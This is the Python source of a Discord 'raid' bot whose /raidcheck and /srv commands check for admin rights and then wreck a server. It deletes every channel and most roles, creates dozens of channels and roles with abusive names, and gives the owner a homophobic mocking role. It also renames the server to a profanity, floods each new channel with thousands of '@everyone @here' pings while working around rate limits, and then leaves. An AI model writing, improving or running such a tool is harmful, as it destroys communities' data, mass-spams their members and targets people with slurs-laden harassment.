# language: Python, file: bot.py
# Raid checker + /srv raid — checks user owner/admin, bot admin, and use_application_commands.
# Run: DISCORD_TOKEN=... python bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🔥",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
LONG_ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂" * 2
GAY_ROLE_NAME = "🏳️‍🌈 𝙂𝘼𝙔 🏳️‍🌈"
SERVER_NAME = "🥀𝑭𝒖𝒄𝒌 𝒚𝒐𝒖😂"

PINGS_PER_CHANNEL = 5000
PER_BURST = 8
BURST_DELAY = 0.55
CHANNEL_COUNT = 96
ROLE_COUNT = 80
FLOOD_CONCURRENCY = 96
CREATE_BATCH = 12
CREATE_SLEEP = 0.12

GLOBAL_RATE = 42.0
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

PING_MSG = "@everyone @here"
bg_tasks = []


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.25))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


def check_raidable(guild: discord.Guild | None, user: discord.Member) -> tuple[bool, str]:
    if guild is None:
        return False, "run this inside a server (not DM)"

    # User checks
    is_owner = (user.id == guild.owner_id)
    user_admin = False
    user_app_cmds = True
    try:
        user_admin = user.guild_permissions.administrator
        user_app_cmds = user.guild_permissions.use_application_commands
    except Exception:
        pass

    # Owner / server application command check
    owner_app_cmds = user_app_cmds
    try:
        if guild.owner is not None:
            owner_app_cmds = guild.owner.guild_permissions.use_application_commands
        else:
            owner_app_cmds = guild.default_role.permissions.use_application_commands
    except Exception:
        owner_app_cmds = True

    # Bot checks
    bot_in_guild = guild.me is not None
    bot_admin = False
    if bot_in_guild:
        try:
            bot_admin = guild.me.guild_permissions.administrator
        except Exception:
            bot_admin = False

    # Build status
    checks = []
    if is_owner:
        checks.append("you are owner")
    elif user_admin:
        checks.append("you have admin")

    if bot_in_guild:
        if bot_admin:
            checks.append("bot has admin")
        else:
            checks.append("bot in server (no admin)")
    else:
        checks.append("bot not in server")

    checks.append(f"app_cmds={'on' if (user_app_cmds and owner_app_cmds) else 'off'}")

    if not user_app_cmds or not owner_app_cmds:
        return False, "❌ use_application_commands disabled · " + " · ".join(checks)

    if is_owner or user_admin or bot_admin:
        return True, "✅ raidable · " + " · ".join(checks) + f" · {guild.member_count} members"

    return False, "❌ no admin/owner and bot has no admin · " + " · ".join(checks)


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=False, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    try:
        await interaction.response.defer(ephemeral=True)
        raidable, reason = check_raidable(interaction.guild, interaction.user)
        embed = discord.Embed(
            title="✅ SERVER IS RAIDABLE" if raidable else "❌ SERVER IS NOT RAIDABLE",
            description=f"**{interaction.guild.name if interaction.guild else 'unknown'}**\n\n{reason}"
                        + ("\n\nRun `/srv` → raid to execute." if raidable else ""),
            color=0x00FF00 if raidable else 0xFF0000,
        )
        await interaction.followup.send(embed=embed, ephemeral=True)
    except Exception as e:
        print(f"[raidcheck] err: {e}")
        try:
            await interaction.followup.send(f"error: {e}", ephemeral=True)
        except Exception:
            pass


async def safe_send(channel, content):
    for attempt in range(4):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                ra = getattr(e, "retry_after", 0.25)
                await asyncio.sleep(ra + random.uniform(0.02, 0.15))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.1)
    return False


async def flood_all_channels(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)
    total = 0

    async def one(ch):
        nonlocal total
        async with sem:
            for i in range(0, PINGS_PER_CHANNEL, PER_BURST):
                size = min(PER_BURST, PINGS_PER_CHANNEL - i)
                await asyncio.gather(
                    *(safe_send(ch, PING_MSG) for _ in range(size)),
                    return_exceptions=True,
                )
                total += size
                if i + PER_BURST < PINGS_PER_CHANNEL:
                    await asyncio.sleep(BURST_DELAY)

    await asyncio.gather(*(one(ch) for ch in channels))
    return total


async def nuke_guild(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"srv raid by {str(invoker)[:480]}")
    stats["channels_deleted"], _ = await run_batched(del_ch, channels, batch_size=8, sleep_between=0.2)

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"srv raid by {str(invoker)[:480]}")
    stats["roles_deleted"], _ = await run_batched(del_role, roles, batch_size=5, sleep_between=0.25)

    created = []
    async def make_ch(n):
        await gate()
        ch = await guild.create_text_channel(CHANNEL_NAMES[n % len(CHANNEL_NAMES)])
        created.append(ch)
        return ch
    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)), batch_size=CREATE_BATCH, sleep_between=CREATE_SLEEP
    )

    async def make_role(_n):
        await gate()
        return await guild.create_role(name=LONG_ROLE_NAME[:100], colour=discord.Colour.random())
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)), batch_size=5, sleep_between=0.25
    )

    try:
        owner = guild.owner
        gay_role = await guild.create_role(
            name=GAY_ROLE_NAME[:100], colour=discord.Colour.from_rgb(255, 105, 180)
        )
        if owner:
            await owner.add_roles(gay_role, reason=f"srv raid by {str(invoker)[:480]}")
        stats["gay_role"] = True
    except (discord.Forbidden, discord.HTTPException):
        stats["gay_role"] = False

    try:
        await guild.edit(name=SERVER_NAME)
        stats["renamed"] = True
    except (discord.Forbidden, discord.HTTPException):
        stats["renamed"] = False

    t = asyncio.create_task(flood_all_channels(created))
    bg_tasks.append(t)
    t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

    try:
        await guild.leave()
    except (discord.Forbidden, discord.HTTPException):
        pass

    return stats


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[
    app_commands.Choice(name="raid", value="raid"),
])
@app_commands.allowed_installs(guilds=False, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    try:
        if action.value != "raid":
            return
        await interaction.response.defer(ephemeral=True)
        raidable, reason = check_raidable(interaction.guild, interaction.user)
        if not raidable:
            await interaction.followup.send(f"❌ not raidable: {reason}", ephemeral=True)
            return
        stats = await nuke_guild(interaction.guild, interaction.user)
        await interaction.followup.send(f"⚠️ srv raid complete: {stats}", ephemeral=True)
    except Exception as e:
        print(f"[srv] err: {e}")
        try:
            await interaction.followup.send(f"error: {e}", ephemeral=True)
        except Exception:
            pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] global sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
